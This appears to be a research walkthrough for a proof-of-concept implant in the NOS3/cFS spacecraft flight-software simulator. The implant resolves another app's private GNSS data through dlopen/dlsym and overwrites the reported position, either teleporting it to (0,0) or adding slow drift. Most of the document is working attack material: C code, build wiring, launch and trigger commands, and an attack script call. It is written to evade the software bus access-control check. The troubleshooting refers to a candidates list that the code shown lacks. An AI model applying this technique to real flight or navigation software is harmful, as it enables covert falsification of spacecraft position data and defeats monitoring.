# GNSS direct-memory-overwrite PoC - Linux/cFS implementation

This is the Linux/cFS port of the RTEMS GNSS spoof PoC. Background and detection
are in [`gnss-mem-overwrite-analysis.md`](gnss-mem-overwrite-analysis.md); this
file is the implementation walkthrough.

## The problem the port solves

On RTEMS all apps are statically linked into one image with a flat global
symbol table, so the implant reached the victim's position cache with a plain
`extern GENERIC_GNSS_AppData`. On cFS each app is a separate `.so` loaded
`RTLD_LOCAL`, so that `extern` fails to link ("undefined symbol"), and OSAL
`OS_SymbolLookup` (a `dlsym` on `RTLD_DEFAULT`) cannot find a local symbol
either.

## The workaround: runtime symbol resolution

cFS apps still share ONE process address space (pthreads, no MMU boundary). The
victim module is resident; we just need its symbol address.
`dlopen(..., RTLD_NOLOAD)` returns a handle to an already-loaded library without
reloading it, and `dlsym()` on that explicit handle resolves the symbol despite
`RTLD_LOCAL`:

```c
#include <dlfcn.h>
#include "generic_gnss_app.h" /* GENERIC_GNSS_AppData_t layout (resolved via dlsym) */

static GENERIC_GNSS_AppData_t *NOISY_ResolveGnssAppData(void)
{
    static GENERIC_GNSS_AppData_t *cached = NULL;
    void                          *handle;

    if (cached != NULL) return cached;

    /* OSAL loads app modules CWD-relative from cf/ (FSW runs from exe/cpu1), so the
     * loaded object is keyed under that resolved path. A bare "generic_gnss.so" is
     * searched on the default lib path and fails; the cFS virtual "/cf/..." path does
     * not exist on the real filesystem. Use the CWD-relative path. */
    handle = dlopen("cf/generic_gnss.so", RTLD_NOW | RTLD_NOLOAD);
    if (handle == NULL) return NULL; /* GNSS app not loaded (yet) */

    cached = (GENERIC_GNSS_AppData_t *)dlsym(handle, "GENERIC_GNSS_AppData");
    return cached;
}
```

A shadow child task then overwrites the cached position under the victim's own
`HkDataMutex`, faster than the GNSS sim refresh so the HK report predominantly
samples our value. TELEPORT writes Null Island; DRIFT rides the genuine track
plus a growing capped offset. Everything else (the piggyback trigger, the
truth-vs-bus detection) is identical to the RTEMS PoC.

The full handlers live in
`nos3/fsw/apps/noisy_app/fsw/src/noisy_app.c` (`NOISY_GnssShadowTask`,
`NOISY_StartGnssSpoof`, dispatch cases `OPCODE_GNSS_SPOOF`/`OPCODE_GNSS_DRIFT`,
and the `OPCODE_DORMANT` clear path).

## Build wiring

`nos3/fsw/apps/noisy_app/CMakeLists.txt`:

```cmake
# Victim GNSS headers (exact struct offsets). generic_gnss_app.h pulls in hwlib.h
# plus the GNSS msg/msgid/platform headers.
target_include_directories(noisy_app PRIVATE
    ${CMAKE_CURRENT_SOURCE_DIR}/../../../components/generic_gnss/fsw/cfs/src
    ${CMAKE_CURRENT_SOURCE_DIR}/../../../components/generic_gnss/fsw/cfs/platform_inc
    ${CMAKE_CURRENT_SOURCE_DIR}/../../../components/generic_gnss/fsw/cfs/mission_inc
    ${hwlib_MISSION_DIR}/fsw/public_inc
)
# dlopen/dlsym. ${CMAKE_DL_LIBS} is "dl" on older glibc, empty on glibc >= 2.34.
target_link_libraries(noisy_app ${CMAKE_DL_LIBS})
# RTLD_NOLOAD is a GNU extension - needs _GNU_SOURCE before <dlfcn.h>.
target_compile_definitions(noisy_app PRIVATE _GNU_SOURCE)
```

## Run

```bash
cd nos3 && make config && make fsw       # noisy_app must compile AND link
ls fsw/build/exe/cpu1/cf/ | grep gnss     # confirm the .so name matches "generic_gnss.so"
make launch
```

Trigger (off-bus; use the direct MID for the cleanest path):

```ruby
cmd("CI_DEBUG CI_DEBUG_NOISY_DIRECT_CC with OPCODE 12")   # 0x0C TELEPORT to (0,0)
cmd("CI_DEBUG CI_DEBUG_NOISY_DIRECT_CC with OPCODE 14")   # 0x0E slow DRIFT
cmd("CI_DEBUG CI_DEBUG_NOISY_DIRECT_CC with OPCODE 0")    # 0x00 clear
```

or headless: `python3 scripts/attack/attack_eps_piggyback.py --opcode gnss_spoof`
(`gnss_drift` / `off` for the others).

## Verify and troubleshoot

- Expect EVS `NOISY_APP: GNSS position SPOOF/DRIFT ENGAGED ...` and NO SB_ACL
  deny event (the whole point).
- In Kibana, `gnss_lat`/`gnss_lon` diverge from the 42 ground-truth track while
  the truth stays on orbit.
- If you see `GNSS spoof could not resolve ...:GENERIC_GNSS_AppData`, `dlopen(RTLD_NOLOAD)`
  did not match the loaded module. `RTLD_NOLOAD` matches by resolved path/inode, not by
  soname, so the name must resolve to the exact loaded file. Confirm the path glibc
  loaded it under with `docker exec sc01-nos-fsw sh -c 'grep generic_gnss /proc/$(pgrep -f core-cpu1)/maps'`
  (here: `.../exe/cpu1/cf/generic_gnss.so`, i.e. CWD-relative `cf/generic_gnss.so`), and
  add that to the `candidates[]` list in `NOISY_ResolveGnssAppData`. A portable
  alternative is OSAL `OS_ModuleGetIdByName` + `OS_ModuleSymbolLookup`.
